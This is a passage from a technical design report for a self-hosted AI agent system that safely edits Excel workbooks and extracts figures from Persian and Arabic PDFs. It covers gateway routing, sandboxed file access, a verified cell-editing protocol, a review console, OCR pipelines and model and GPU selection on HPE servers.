- human "Allow" gates on risky steps;
- schedules, heartbeats and webhook triggers;
- a Lead agent that coordinates specialists;
- versioned skills;
- spend caps, a kill switch and audit-log export;
- per-tool Allow, Ask or Off settings for MCP tools.

Its background runs use Claude Code (the Claude Agent SDK) inside the container, and every model call goes through Forge's gateway, which has three tiers: Fast, Build and Deep.

**The recommended connection** is to set `FORGE_ALLOW_PRIVATE_PROVIDER=1` and point Forge's Anthropic-compatible provider at LiteLLM. LiteLLM is an open-source gateway that routes requests to model servers; its Rust gateway serves the Anthropic `/v1/messages` format ([LiteLLM 1.111](https://docs.litellm.ai/release_notes/v1.111.0/v1-111-0.md)). LiteLLM in turn calls vLLM, which serves `/v1/messages` natively ([vLLM](https://docs.vllm.ai/en/stable/api/vllm/entrypoints/anthropic/serving/)). vLLM documents exactly this use: Claude Code against "any model served by vLLM with proper tool calling support" ([vLLM docs](https://docs.vllm.ai/en/stable/serving/integrations/claude_code/)).

Two rules apply:

- Omit `/v1` from the base URL, because Claude Code appends `/v1/messages` itself ([community write-up](https://allanchan339.github.io/bug-fixes/2026/04/19/Claude-code-vLLM.html)).
- Model names must match vLLM's served names.

This path avoids Forge's OpenAI translation, which loses PDF input, extended thinking and prompt caching.

Not needing those three features is part of the design:

- **PDF input:** PDFs reach agents as extracted text plus page images from the Section 6 pipeline.
- **Prompt caching:** Claude Code's `cache_control` markers are ignored by non-Anthropic servers ([gateway compatibility](https://code.claude.com/docs/en/llm-gateway-protocol)). vLLM still reuses repeated prompt prefixes on its own.
- **Extended thinking:** not required by any step.

Other things that degrade on a non-Claude model:

- MCP tool search falls back to loading every tool up front, which is one more reason to keep tool sets small.
- Token counts become estimates.
- Gateways must stream keep-alive pings, or idle timeouts trip.

The OpenAI-compatible mode is the **fallback**. It supports text, images, tools, structured output and streaming, which covers everything the clerks need.

**The risk to state plainly.** Anthropic "doesn't support routing Claude Code to non-Claude models through any gateway" ([Claude Code docs](https://code.claude.com/docs/en/llm-gateway)). Whether the Agent SDK behaves exactly like the command-line tool against such a model is unverified. Phase 0 of the rollout therefore includes a harness test on the gold set.

If the test fails, the runner-up is the **OpenHands SDK** (MIT core, one Docker sandbox per conversation), called from Forge as a tool ([harness comparison](https://tech.grahammiranda.com/ai-coding-harness-comparison/)). The choice matters: one 2026 preprint found large differences in success and token use between harnesses on the same model ([arXiv 2607.22585](https://arxiv.org/html/2607.22585)). Package house procedures such as "reconcile bank statement" or "normalise Jalali dates" in the open Agent Skills format, which works across harnesses ([agentskills.io](https://agentskills.io/)).

### Making tool calls reliable on open models

Three server-side levers matter most:

- **Constrained decoding.** vLLM always forces the output to match the tool's schema when a call is marked `tool_choice="required"` or names a tool. For `auto` calls, `strict: true` opts in ([vLLM tool calling](https://docs.vllm.ai/en/stable/features/tool_calling/)).
- **Small, curated tool sets.**
- **Argument validation before execution.**

Arabic user prompts cut tool-calling accuracy by about 5–10% ([arXiv 2601.05101](https://arxiv.org/html/2601.05101v1)). Persian was not measured. Keep tool names, schemas and system prompts in English, and let users and documents be in any of the three languages. Serving choices matter as much as the model: two endpoints of the same gpt-oss-120b model scored 22% and 37% on one tool-calling test ([ecorpit](https://ecorpit.com/open-model-production-gap-tooling-decision-2026/)).

### How agents should access files: check-out and check-in, never a shared mount

Mounting the library into agent containers (for example with rclone or davfs) weakens auditing, locking and permissions. A sandbox also "does not protect what is mounted into it" ([The New Stack](https://thenewstack.io/ai-agent-sandboxing-kubernetes/)).

The recommended flow:

1. `checkout` copies files into `/workspace/in` as read-only, with their ETags and hashes recorded.
2. The agent works on copies in `/workspace/out`.
3. `propose_change_set` uploads the outputs to the Change-Set Service.
4. Write-back happens only after approval, done by the service, as described in Section 2.

Each digital employee has its own Nextcloud service account with read-only access to its scope. Only the Change-Set Service holds write credentials. Run Forge's team containers under a gVisor or Kata runtime (both isolate containers more strongly than standard Docker) with default-deny egress. The only allowed destinations are LiteLLM, the Library MCP and the Change-Set API ([Kubernetes Agent Sandbox](https://kubernetes.io/blog/2026/03/20/running-agents-on-kubernetes-with-agent-sandbox)).

---

## 4. Safe programmatic .xlsx editing: patch surgically, recalculate on copies, diff every cell

### openpyxl is unmaintained and damages complex workbooks on save

**openpyxl** is the standard Python library for .xlsx files. It is still at **3.1.5 (June 2024)**, and its 3.2 beta was yanked ([PyPI](https://pypi.org/project/openpyxl/)). On save it rebuilds the whole file from its own data model, so anything it does not model is lost. Its own tutorial says "shapes will be lost" ([tutorial](https://openpyxl.readthedocs.io/en/stable/tutorial.html)). Anthropic's xlsx skill adds that saving "drops its text boxes, shapes and slicers", and that loading with `data_only=True` and then saving replaces every formula with a constant ([SKILL.md](https://github.com/anthropics/skills/blob/main/skills/xlsx/SKILL.md)).

Unverified source analysis adds more losses:

- slicers, sparklines and the extended (x14) conditional-formatting and validation rules;
- threaded comments, form controls and dynamic-array metadata;
- cached formula values, which are written empty.

openpyxl also does not guard against XML-bomb attacks unless `defusedxml` is installed ([docs](https://openpyxl.readthedocs.io/en/stable/)).

The alternatives fare no better:

- pandas keeps only values.
- **ExcelJS** shows minimal maintenance, with 673 open issues ([GitHub](https://github.com/exceljs/exceljs)).
- **SheetJS** Community Edition does not write styles.
- Apache POI and Excelize preserve more, but still rebuild the parts they touch ([POI](https://poi.apache.org/components/spreadsheet/eval.html); [Excelize](https://github.com/qax-os/excelize)).

Running real Excel unattended on a Windows server is "not recommend[ed]" and unsupported by Microsoft, and its licence terms prevent serving client requests that way ([Microsoft](https://support.microsoft.com/en-us/topic/considerations-for-server-side-automation-of-office-48bcfe93-8a89-47f1-0bce-017433ad79e2)).

### Recommended combination

| Job | Tool |
|---|---|
| **Read** | `python-calamine` for fast cached values ([calamine](https://github.com/tafia/calamine)), plus openpyxl in read mode for formulas, styles and rule metadata. Always with `defusedxml` |
| **Write** | An in-house **"xlsx surgeon"** (Python `zipfile` + `lxml`). It edits only the target `<c>` cell elements inside the sheet XML, appends to the shared-strings table, keeps each cell's style index, deletes stale cached values, sets `fullCalcOnLoad`, and copies every other part of the file byte-for-byte. This is the only approach that guarantees untouched content stays untouched |
| **Recalculate** | Pinned **LibreOffice ≥ 24.8** headless, on a throwaway copy, never as the saver. 24.8 added XLOOKUP, XMATCH, FILTER, SORT, UNIQUE, SEQUENCE and LET ([LibreOffice help](https://help.libreoffice.org/latest/hi/text/scalc/01/func_xlookup.html)); LAMBDA-family support in later releases is unverified |
| **Structural edits and second opinion** | **Aspose.Cells for .NET**: $3,597 for the Developer OEM licence or $5,995 for Site Small Business, perpetual ([Aspose pricing](https://purchase.aspose.com/pricing/cells/net/)). It handles structural edits (inserting rows or sheets) behind the same fingerprint gate, and acts as a second recalculation oracle. Any disagreement with LibreOffice on a value flags that cell for a human. Its fidelity claims are vendor claims; test them on the company's workbooks |
| **Formulas** | Follow Anthropic's skill rules: formulas, never hard-coded results; match the existing conventions exactly; write only the top-left cell of merged ranges; use the `_xlfn.` prefix for newer functions; zero new formula errors |

### The safe-edit protocol (a transaction for every edit)

1. **Ingest.** Store the original immutably, with its hash and version.
2. **Fingerprint before.** Record:
   - a SHA-256 hash of every part inside the .xlsx package;
   - per sheet: the RTL flag, cell and formula counts, and error counts;
   - merged ranges, conditional-formatting and validation counts and ranges, tables, and defined names;
   - counts of charts, pivots, slicers and comments;
   - whether macros, external links or dynamic-array metadata are present.
3. **Plan.** The agent emits an explicit change list: `{sheet, cell, old_formula, old_value, new_formula or new_value, reason, evidence_ref}`. Structural edits are refused unless they go through the Aspose path.
4. **Patch a copy** with the surgeon.
5. **Fingerprint after** and assert:
   - every untouched part is byte-identical;
   - all counts match;
   - only the planned cells differ.
6. **Recalculate a second copy** with LibreOffice. List the cells it could not compute.
7. **Error scan.** Any new #REF!, #VALUE!, #NAME?, #DIV/0!, #N/A, #NUM!, #NULL!, #SPILL! or #CALC! error blocks the change. Errors that predate the edit are recorded separately, because "an error you introduced looks exactly like one you inherited" ([SKILL.md](https://github.com/anthropics/skills/blob/main/skills/xlsx/SKILL.md)).
8. **Control totals and check cells.** These must equal their expected values (Section 8). List every value that moved as a consequence of the edit.
9. **Diff to the Review Console.**
10. **On approval,** apply as a new version through the Change-Set Service, keeping the previous version.
11. **On any failed invariant,** abort, keep the original, and report.

### Cell-level diffs: one extractor for both checking and display

Existing tools have limits. ExcelCompare compares cell by cell at the same address and is confused by inserted rows ([GitHub](https://github.com/na-ka-na/ExcelCompare)). **daff** aligns table rows by key but ignores formulas and styles ([GitHub](https://github.com/paulfitz/daff)). Build the diff from the same streaming extractor the fingerprint uses, so that what is verified is exactly what is shown.

Each cell record holds:

- the formula, normalised;
- the cached value and its type;
- the number-format code and a hash of the resolved style;
- merge membership, plus flags for hyperlinks and comments.

The diff classifies each change as formula changed, input changed, **value changed only through recalculation**, format-only, added or removed. Agent edits are shown separately from their consequences.

Rows align by address, because the protocol forbids structural edits. Tables with declared keys align by key, daff-style. A part-level diff reports changed charts and pivots.

Language-aware comparison is essential. Show "visually identical but different bytes" changes distinctly. Arabic ي (U+064A) versus Persian ی (U+06CC), or Persian digits stored as text, are classic silent changes that break lookups.

---

## 5. The review UI: a custom diff console, with ONLYOFFICE for full-workbook context

### Component landscape

| Component | Licence and price | Workbook fidelity | RTL | Live updates | Verdict |
|---|---|---|---|---|---|
| **AG Grid Community** | MIT | Grid, not a workbook | `enableRtl` (not re-verified) | Via your own SSE stream | **Core of the diff table** |
| Univer | Apache-2.0 core; xlsx import/export, collaboration, pivots and charts need the commercial Server SDK, Business tier from $1,000 a year ([pricing](https://univer.ai/pricing); [GitHub](https://github.com/dream-num/univer)) | Good canvas spreadsheet | Unknown | Command API | Optional sheet-context view |
| FortuneSheet | MIT; no pivots or charts; API "may change before 1.0" ([GitHub](https://github.com/ruilisi/fortune-sheet)) | Medium | Not mentioned | Yes | Fallback |
| Luckysheet | Archived in favour of Univer (not re-verified) ([GitHub](https://github.com/dream-num/Luckysheet)) | — | — | — | Do not use |
| Handsontable | Enterprise only, priced per end user, quote; HyperFormula is GPLv3 or commercial ([pricing](https://handsontable.com/pricing)) | Grid | Not stated | Yes | No advantage |
| jspreadsheet | CE is MIT, Pro is commercial (not re-verified) | Grid | ? | Yes | No advantage |
| SpreadJS | $999 per developer plus $1,499 per internal hostname per year ([pricing](https://developer.mescius.com/spreadjs/pricing)) | Best commercial in-browser renderer (not benchmarked) | `rightToLeft` option (not re-verified) | Yes | Runner-up for whole-workbook view |
| ONLYOFFICE embedded | Enterprise; Live Viewer in Enterprise only ([editions](https://www.onlyoffice.com/compare-editions.aspx)) | Highest (native OOXML) | Rough | Reload on new version; Automation API add-on | **"Open full workbook" link** |
| Collabora embedded | As above | LibreOffice-level | Mature | PostMessage API | If ONLYOFFICE is not chosen |

### Recommended review UI

Build a **Review Console** as a React application behind single sign-on, linked from Forge's approval notifications and from Nextcloud. It has three panes.

**Left pane: the change list.** Change sets are ranked by risk tier and value. Each change set shows:

- the agent's stated plan and target ranges;
- the deterministic check results;
- the checker model's verdict.

**Centre pane: the cell diff.** An AG Grid table, mirrored for RTL sheets, shows sheet, cell, old and new formula, old and new value, format changes, and the dependent values that moved. Raw and normalised forms appear side by side. Each date is shown in its source calendar and in ISO Gregorian form (YYYY-MM-DD), so readers of all three languages see the same fact.

**Right pane: the evidence.** The source PDF page with the bounding box highlighted, the extracted value, and the confidence. One click opens the proposed workbook, and the current version, in ONLYOFFICE in read-only mode. The proposed copy lives in a hidden, ACL-restricted staging folder in Nextcloud, so the viewer needs no special integration.

Live watching is served by Forge's run view for the agent's progress, plus a server-sent-events (SSE) stream of change-set states in the console.

This design works with the chosen versioning mechanism by construction. The console reads only the change-set records and staged files that the Change-Set Service produces. SpreadJS is the runner-up if executives require pixel-faithful whole-workbook rendering in the browser.

---

## 6. Persian and Arabic PDFs: never trust the text layer, and make every number earn its place

### Why the text layer lies

A PDF's text layer is the hidden machine-readable text behind what you see on the page. In Persian and Arabic PDFs it fails in four predictable ways:

- **Presentation-form characters in reversed (visual) order.** NFKC, the standard Unicode normalisation, folds these special letter shapes back to base letters, but it does not restore the order ([arabic-repair](https://pypi.org/project/arabic-repair/)).
- **Missing or wrong character maps from legacy Persian fonts.** Pre-Unicode encodings such as Iran System map letters to Latin codes and come out as garbage ([Wikipedia](https://en.wikipedia.org/wiki/Iran_System_encoding)).
- **Shaped glyphs with no Unicode mapping**, which extract as disjoint or reversed text ([PDF Association](https://pdfa.org/wp-content/uploads/2020/06/OctoberPDFest-2020-Support-of-complex-scripts-in-PDF-Alexey-Subach.pdf)).
- **Library disagreements.** One source says PyMuPDF already returns logical order. An older one says it returns reversed words. Behaviour depends on how the PDF was produced and on the library version, so test on the company's own corpus.

The standard repair is NFKC first, then the Unicode bidirectional algorithm (UAX #9) applied only to runs of right-to-left text, leaving numbers and Latin text in place ([pdf-inspector](https://instagit.com/firecrawl/pdf-inspector/pdf-inspector-rtl-cjk-text-extraction/); [UAX #9](https://www.unicode.org/reports/tr9/)). Then apply language-specific letter mapping.

For extraction, prefer **pypdfium2** (Apache/BSD) or Poppler. PyMuPDF is AGPL or commercial ([licence](https://pymupdf.readthedocs.io/en/latest/about.html#license-and-copyright)).

Route a page to OCR if any of these fire:

- presentation-form characters exceed about 5% of the page;
- Latin letters dominate on a page that renders as Persian;
- reversed words match the dictionary better than forward ones;
- replacement or private-use characters appear;
- the page is an image with almost no text;
- the text layer disagrees with a quick OCR pass.

For financial documents, **always run OCR and cross-check it against the text layer**. That closes off silent text-layer errors in numbers.

### OCR accuracy evidence: VLMs lead, but nothing is good enough to post unreviewed

Two kinds of reader compete. Classic OCR engines such as Tesseract recognise characters. Vision-language models (VLMs) read the page image and write the text out, the way a multimodal LLM would.

**Arabic.** On KITAB-Bench, VLMs beat classic OCR by about 60% in character error rate (CER), but the best system reached only about 65% on PDF-to-Markdown conversion ([arXiv 2502.14949](https://arxiv.org/abs/2502.14949v1)). On Misraj-DocOCR, which is vendor-run and uses model versions from September 2025, the results were ([Misraj](https://misraj.ai/en/blogs/best-arabic-ocr-models-2026)):

| System | Word error rate (WER) | Character error rate (CER) | Table structure (TEDS, higher is better) |
|---|---|---|---|
| Baseer (the vendor's own model) | 0.25 | 0.53 | 66 |
| Gemini 2.5 Pro (cloud yardstick) | 0.37 | 0.31 | 52 |
| Azure Document Intelligence (cloud yardstick) | 0.44 | 0.27 | 42 |
| dots.ocr (open) | 0.50 | 0.40 | 40 |
| Qwen2.5-VL-32B (open) | 0.76 | 0.59 | 41 |

**Persian.** On 750 printed lines, a small Kraken-based model (ParisaOCR) scored 0.39% CER, Tesseract `fas` 1.19%, and a Gemini model 0.36%. This was author-run, on printed text only ([HF card](https://huggingface.co/givia/ParisaOCR)). In an eight-page test PaddleOCR beat Tesseract, and on a table with Persian digits the gap was 16.8% versus 53.1% CER. That sample is tiny ([quasa.io](https://quasa.io/fa/media/paddleocr-ya-tesseract-bray-farsy-khtay-noysh-dr-brabr)).

**VLMs hallucinate.** DeepSeek-OCR's error rate jumps when the script is masked, which suggests it leans on language priors ([arXiv 2605.27750](https://arxiv.org/html/2605.27750v2)). A Persian study found VLMs weak specifically **on numerals and embedded English** ([Qom journal](https://stim.qom.ac.ir/article_4523.html?lang=en)). Chaining Tesseract into a Qwen VLM improved Arabic CER from 40.2% to 32.7% ([arXiv 2608.22366](https://arxiv.org/pdf/2608.22366)), which supports pairing different kinds of reader.

**Licences decide part of the shortlist:**

- **PaddleOCR-VL** (0.9B parameters, Apache-2.0) lists Persian and Arabic among its 109 languages ([arXiv 2510.14528](https://arxiv.org/pdf/2510.14528)).
- The newer PP-OCRv6 does *not* cover Arabic script ([PaddleOCR wiki](https://github.com/PaddlePaddle/PaddleOCR/wiki)).
- Datalab's Surya, Marker and Chandra models are free only below $5M ($2M for Chandra) in revenue and funding ([Datalab](https://documentation.datalab.to/docs/on-prem/overview)).
- ABBYY FineReader Engine licenses Arabic and Farsi as separate add-ons ([ABBYY](https://support.abbyy.com/hc/en-us/articles/360016365800)).
- Mistral OCR 4 (June 2026) offers a self-hosted container covering 170 languages, but Persian and Arabic are not separately confirmed ([Mistral](https://mistral.ai/news/ocr-4)).

### The recommended extraction pipeline

1. **Ingest.**
   - Hash the file and repair it with qpdf.
   - Detect the script per page: Persian by the letters پ چ ژ گ ک ی, Arabic by ة ك ي, plus the digit set.
   - Classify the document type with the Fast model.
2. **Text-layer gate.** Good pages take the pypdfium2 text plus normalisation. Bad pages are rendered at 300–400 DPI, deskewed, and sent to OCR (OCRmyPDF tools; [OCRmyPDF](https://github.com/ocrmypdf/OCRmyPDF)).
3. **Reader A, for layout, text and tables:** PaddleOCR-VL-1.5. It runs at about 1.8 pages per second on one H800 GPU under vLLM, using about 46 GB of GPU memory at large batch sizes ([arXiv 2601.21957](https://arxiv.org/pdf/2601.21957)).
4. **Reader B, an independent family:** a Qwen3-VL model (7–32B, sized after the bake-off), returning per-field or per-row JSON constrained to a schema.
5. **Reader C, a classic engine:** Tesseract `fas`/`ara` from tessdata_best, or ParisaOCR, used to break ties on crops of disputed digits.
6. **By document type:**
   - *Statements:* table structure from page geometry (for born-digital files) or from Reader A (for scans). Mirror the column order for RTL tables. Check that running balances and column sums hold.
   - *Invoices:* check quantity × price = line total, and sum of lines + VAT = total (UAE VAT is 5%; [FTA](https://tax.gov.ae/en/taxes/vat.aspx)). Validate IDs. On bilingual Arabic/English invoices, require both language versions of a field to agree.
   - *Contracts and letters:* full text for retrieval. Extract dates with calendar detection, and amounts in both digits and words.
7. **Accept a value** only when A and B agree after normalisation *and* the arithmetic and checksum gates pass. Otherwise re-read the crop with Reader C. If it is still unresolved, it goes to the human queue.
8. **Store** the raw, normalised and parsed values with page, bounding box, engine and version. The bounding box is what lets the Review Console link a figure to its source.

**Sizing (estimate).** Two readers plus re-reads cost about 2–3 GPU-seconds per page, so roughly one GPU per 1,500–2,500 pages per hour. Dense Persian bank statements produce more tokens per page than English papers, so measure on real pages.

### Digits, calendars, numbers and checksums

**Digits.** Persian digits are U+06F0–06F9 and Arabic-Indic digits are U+0660–0669. They differ visibly only for 4, 5 and 6. Map both to ASCII in numeric and date fields only, and keep the raw string. Treat the separators by field type:

- ٬ (U+066C), "," and "،" are thousands separators;
- ٫ (U+066B) and "." are decimal marks;
- "/" is a decimal mark in Persian amounts but a date separator elsewhere.

Tokens that mix digit sets are a red flag, usually an OCR error.

**Letters.** Normalise only per detected language, and only in search and match keys:

- Persian keys map ي→ی and ك→ک;
- Arabic keys map the other way and fold the alef variants;
- never "persianise" Arabic names or "arabise" Persian ones in stored values.

Keep ZWNJ (U+200C, the Persian half-space) in display text. Strip bidirectional control characters from numbers ([Unicode chart](https://www.unicode.org/charts/PDF/U0600.pdf)).

**Calendars.** Detect the calendar before converting:

- a year of 1300–1499 with a Jalali month name or the ش suffix means Jalali (Persian solar);
- a year of 1340–1500 with a Hijri month name or the هـ or ق suffix means Hijri (Islamic lunar);
- a year of 1900–2100 means Gregorian, read as dd/mm/yyyy for UAE documents;
- ambiguous 13xx–14xx years are flagged, not guessed.

For Jalali, use a library implementing the 33-year leap rule, under which 1403 is a leap year ([timeanddate](https://www.timeanddate.com/date/iran-leap-year.html)). Avoid the 2820-year rule, which disagrees with printed calendars ([ICU4X issue](https://redirect.github.com/unicode-org/icu4x/issues/4713)). For Hijri, use **hijridate 2.6.0** (Umm al-Qura calendar, valid for 1343–1500 AH; [PyPI](https://pypi.org/project/hijridate/)). Different Hijri sources can disagree by a day, so pin test tables. Store dates as ISO Gregorian, with the original string and the detected calendar alongside.

**Currency.** Always record the unit explicitly: AED, or IRR with Toman flagged as a display unit equal to 10 Rial.

**Checksums are free error detectors:**

- IBAN mod-97 for both the UAE (23 characters) and the Iranian Sheba number (26 characters) ([Wikipedia](https://en.wikipedia.org/wiki/International_Bank_Account_Number));
- the Luhn check for card numbers;
- the Iranian national ID check digit ([fa.wikipedia](https://fa.wikipedia.org/wiki/کارت_شناسایی_ملی)).

The UAE tax registration number (TRN) has only a format check offline; there is no published check-digit algorithm ([LookupTax](https://lookuptax.com/docs/validate/united-arab-emirates/trn)).

**Inside workbooks.** RTL is a per-sheet view flag (`sheetView@rightToLeft`; [Open XML SDK](https://learn.microsoft.com/en-us/dotnet/api/documentformat.openxml.spreadsheet.sheetview.righttoleft)). Hijri display uses the B2 calendar prefix in number formats ([Tech Community](https://techcommunity.microsoft.com/discussions/excelgeneral/i-would-like-to-convert-between-the-hijri-calendar-date-and-the-gregorian-calend/3973217)). Excel 2016 and later reportedly offer a "Persian" calendar type with a format such as `[$-fa-IR,96]`, but some users reported it missing, so verify it ([Faradars](https://blog.faradars.org/%D8%AA%D8%A7%D8%B1%DB%8C%D8%AE-%D8%B4%D9%85%D8%B3%DB%8C-%D8%AF%D8%B1-%D8%A7%DA%A9%D8%B3%D9%84/)). LibreOffice has known Persian-calendar bugs ([bug 143912](https://www.libreoffice.org/get-help/bug/show_bug.cgi?id=143912)).

The safe default: store dates as Gregorian date serials, and let agents add Jalali or Hijri **helper columns as text**. Never convert an existing text-date column silently.

**Gate for unreviewed posting.** A field type may skip review only when the gold set shows at least 99.5% exact match on numbers and dates and zero undetected errors above materiality. These thresholds are engineering judgement, not a published standard.

---

## 7. Models, fully self-hosted: what to run, on which HPE servers, and how much

### The honest quality gap

On independent Terminal-Bench 4.x runs by Artificial Analysis ([GPUwerk, 7 Dec 2026](https://gpuwerk.com/blog/best-open-weight-coding-models/)), and on Vals AI's run of Claude Opus 5.5 ([Vals AI](https://vals.ai/models/anthropic_claude-opus-5-5)):

| Model | Terminal-Bench 4.1 / 4.0 | Weights / licence |
|---|---|---|
| Claude Opus 5.5 (yardstick) | – / 61.62 (Vals AI; 66.4 vendor-reported) | Cloud only |
| Kimi K3.1 Pro | 68.2 / 67.2 | About 1.56 TB at MXFP4; custom licence |
| GLM-5.3-Flash | 32.8 / 32.8 | 204 GB at NVFP4; MIT (per GPUwerk) |
| DeepSeek V4.1 Flash | 32.3 / 33.8 | MIT |
| Qwen4-35B-A3B (released 3 Dec 2026) | 21.2 / – | Apache-2.0 |

The two runs used different runners, so compare them loosely. The conclusion still holds: **open models that fit on four GPUs score about half of the frontier.** Kimi K3.1 Pro matches the frontier, but it needs about 2 TB of GPU memory once working memory is included.

Vendor-reported Terminal-Bench 2.1 scores for open models (around 88–90) are not comparable with these independent 4.x runs ([summary](https://www.thundercompute.com/blog/best-open-source-llms)). On the Artificial Analysis intelligence index, reports of the open-versus-closed gap conflict: 12 points ([Cybernews](https://cybernews.com/ai-news/artificial-analysis-leaderboard-update-open-weight-ai-ranking-hit/)) or 26 points ([implicator.ai](https://www.implicator.ai/artificial-analysis-index-v5-open-model-gap/)). One report claimed Kimi K3.1 Pro's weights were "not released"; that is out of date, because they were released on 4–5 November 2026 ([TechNode](https://technode.com/2026/11/05/moonshot-ai-releases-kimi-k3-1-pro-model-weights/)).

**Persian and Arabic.** No benchmark ranks these large models in either language:

- In Persian, the evidence covers only small models: Gemma 3 12B led seven 7–12B models on DivanBench ([summary](https://hussain-nazary.github.io/persian-ai-2026-local-models.html)).
- In Arabic, Falcon-H1 Arabic 34B self-reports 75.36 on the Open Arabic LLM Leaderboard ([itbrief](https://itbrief.asia/story/uae-s-falcon-h1-arabic-tops-open-arabic-llm-rankings)).
- Gemma 4 claims coverage of more than 140 languages ([model card](https://ai.google.dev/gemma/docs/core/model_card_4)).

**How the design closes the gap:**

- deterministic tools do every calculation and every cell write;
- tool calls are schema-constrained;
- every write is verified by recalculation and source re-extraction;
- an independent checker from another model family reviews each change set;
- runbooks are narrow skills;
- step budgets are bounded;
- the brain runs at FP8 or the vendor's own 4-bit weights, never 1–3-bit builds;
- human approval is tiered by risk.

### Models by role

| Role | Recommended | Runner-up | Size and fit |
|---|---|---|---|
| Agent brain (Forge Build and Deep tiers) | **GLM-5.3-Flash** (320B total / 18B active, 1M context, multimodal; [Z.ai](https://docs.z.ai/guides/llm/glm-5.3-flash.md)) | DeepSeek V4.1 Flash (552B / about 16B active, MIT; [Artificial Analysis](https://artificialanalysis.ai/models/comparisons/deepseek-v4-1-flash-vs-glm-5-3-flash)) | GLM at NVFP4 on 4×96 GB, or FP8 on 4×141 GB. DeepSeek at FP8 needs 8×141 GB, so it is a candidate only at the 1,000-user tier |
| Fast (Forge Fast tier) | **Qwen4-35B-A3B** (Apache-2.0) | Qwen3.8-27B | About 35 GB at FP8; one 96 GB card |
| Checker (called by the Change-Set Service, not by the agent) | **Qwen3.8-27B** (different family from GLM) | Gemma 4 mid-size | About 27 GB at FP8 |
| Vision readers / OCR | **PaddleOCR-VL-1.5 + Qwen3-VL**, plus Tesseract | dots.ocr; Baseer for Arabic | Together on one 96 GB card |
| Embeddings / reranker | **Qwen3-Embedding-8B + Qwen3-Reranker** (Apache-2.0; [Qwen](https://qwenlm.github.io/blog/qwen3-embedding)) | BGE-M3 (MIT; [HF](https://huggingface.co/BAAI/bge-m3)) | One card. Avoid jina-v3: its weights are non-commercial ([HF](https://huggingface.co/jinaai/jina-embeddings-v3)) |
| Arabic fallback (optional) | Falcon-H1 Arabic 34B | — | One card |
| Deep tier upgrade (1,000-user tier only) | Kimi K3.1 Pro | — | About 16 H200 across two nodes; licence terms need review |

On Persian retrieval (the FaMTEB benchmark), jina-v3 led and BGE-M3 led reranking ([arXiv 2502.11571](https://arxiv.org/pdf/2502.11571)). No FaMTEB result exists for Qwen3-Embedding, so test it against BGE-M3 on an internal query set before fixing the choice. The fix matters: Nextcloud Context Chat cannot change its embedding model without a reinstall.

GLM-5.3-Flash's licence is not stated on Z.ai's page. GPUwerk lists it as MIT. Confirm it on the official model card before purchase.

### Serving stack and gateway

**vLLM v0.35.0** (8 Dec 2026) is the engine ([releases](https://github.com/vllm-project/vllm/releases)). It serves both OpenAI- and Anthropic-compatible endpoints, has per-model tool-call parsers, and offers several structured-output backends.

The alternatives:

- **SGLang** is the runner-up; it is strongest for structured output and heavy prompt-prefix reuse ([Red Hat](https://developers.redhat.com/index%2ephp/articles/2026/10/14/vllm-vs-sglang-choosing-the-right-inference-engine-for-your-workload)).
- **TGI** is archived and should not be used ([migration guide](https://www.spheron.network/blog/migrate-tgi-to-vllm-sglang-2026/)).
- **TensorRT-LLM / NIM** require NVIDIA AI Enterprise at $4,500 per GPU per year ([NVIDIA](https://docs.nvidia.com/ai-enterprise/planning-resource/licensing-guide/latest/pricing.html)). vLLM needs no such licence.
- **llama.cpp** suits small CPU models only.

**LiteLLM** is the single internal gateway, run as two replicas. It provides aliases, per-team keys, budgets, fallbacks and request logging ([budget fallbacks](https://docs.litellm.ai/docs/proxy/budget_fallbacks)). Its priority scheduler is a beta and ignores `/v1/messages` traffic ([scheduler](https://docs.litellm.ai/docs/scheduler)). Interactive and batch work are therefore separated into **separate vLLM pools**, not by gateway priority. At about 5–20 requests per second (an estimate), LiteLLM's measured ceiling of about 110 requests per second per three CPU cores is ample. Bifrost is faster ([benchmark](https://computingforgeeks.com/litellm-vs-bifrost/)), but that is not needed.

**Deployment.** Run Docker Compose with the NVIDIA container toolkit on bare-metal GPU nodes through the 100-user tier. Move to Kubernetes with the GPU Operator and llm-d only at the 1,000-user tier. llm-d routes each request to the replica that already holds its prompt prefix in memory.

**Routing design:**

| Caller | LiteLLM alias | Backend |
|---|---|---|
| Forge Fast | `fast` | Qwen4 pool |
| Forge Build | `build` | GLM interactive pool |
| Forge Deep | `deep` | GLM with a larger reasoning budget; later, optionally, Kimi K3.1 Pro |
| Change-Set Service | `check` | Qwen3.8 |
| OCR pipeline | `vlm` | Reader pool |
| Search | `embed`, `rerank` | Embedding pool |

The fallback order is deep, then build, then **queue**. On financial edits the system never silently downgrades to a weaker model; it fails visibly instead. Each agent session sticks to one replica, so its prompt-prefix cache is reused.

### HPE hardware: which servers take which GPUs

The 96–141 GB cards need the right chassis:

- The **DL380a Gen12** (4U) takes up to 8 RTX PRO 6000 per HPE's launch announcement ([HPE newsroom](https://www.hpe.com/us/en/newsroom/press-release/2025/08/hpe-helps-enterprises-drive-agentic-and-physical-ai-innovation-with-systems-accelerated-by-nvidia-blackwell-and-the-latest-nvidia-ai-models.html)). QuickSpecs say "up to 10 double-wide" ([QuickSpecs](https://www.hpe.com/us/en/collaterals/collateral.a00047453enw.html)); the 600 W cards may cap at 8.
- HPE's **H200 NVL** listing names the DL380a Gen12 and the **DL385 Gen11** ([HPE accelerators](https://www.hpe.com/us/en/collaterals/collateral.c04123180.html)).

**Do not plan on the Gen11 "a" chassis for these cards.** The existing **DL380a Gen11** is *not* listed for H200 NVL or RTX PRO 6000. Treat it as a host for L40S, H100 NVL or L4 cards until HPE confirms otherwise. The older **Gen10 and Gen10 Plus DL380s** are realistically hosts for L4-class cards, which suit embeddings, OCR and small models ([HPE Community](https://community.hpe.com/t5/proliant-servers-ml-dl-sl/nvidia-a40-gpu-is-unknown-on-dl380-g10plus-server/td-p/7198381)). Everything else, including Nextcloud, ONLYOFFICE, PostgreSQL, Forge, LiteLLM, Temporal, the LibreOffice recalculation workers and the CPU OCR, runs on the existing ProLiants and VMs.

**The cards compared:**

| Card | Memory | Street price | Price per GB | Throughput |
|---|---|---|---|---|
| RTX PRO 6000 Server Edition | 96 GB, 600 W, FP4/FP8 ([NVIDIA](https://www.nvidia.com/en-us/data-center/rtx-pro-6000-blackwell-server-edition.md)) | About $15–20k ([Enzu](https://enzu.com/nvidia-rtx-pro-6000.php)) | About $156–208 | Lower |
| H200 NVL | 141 GB | About $28–34k ([Enzu](https://enzu.com/nvidia-h200.php)) | About $199–241 | About 3.4× higher on a large FP8 mixture-of-experts model at high concurrency |

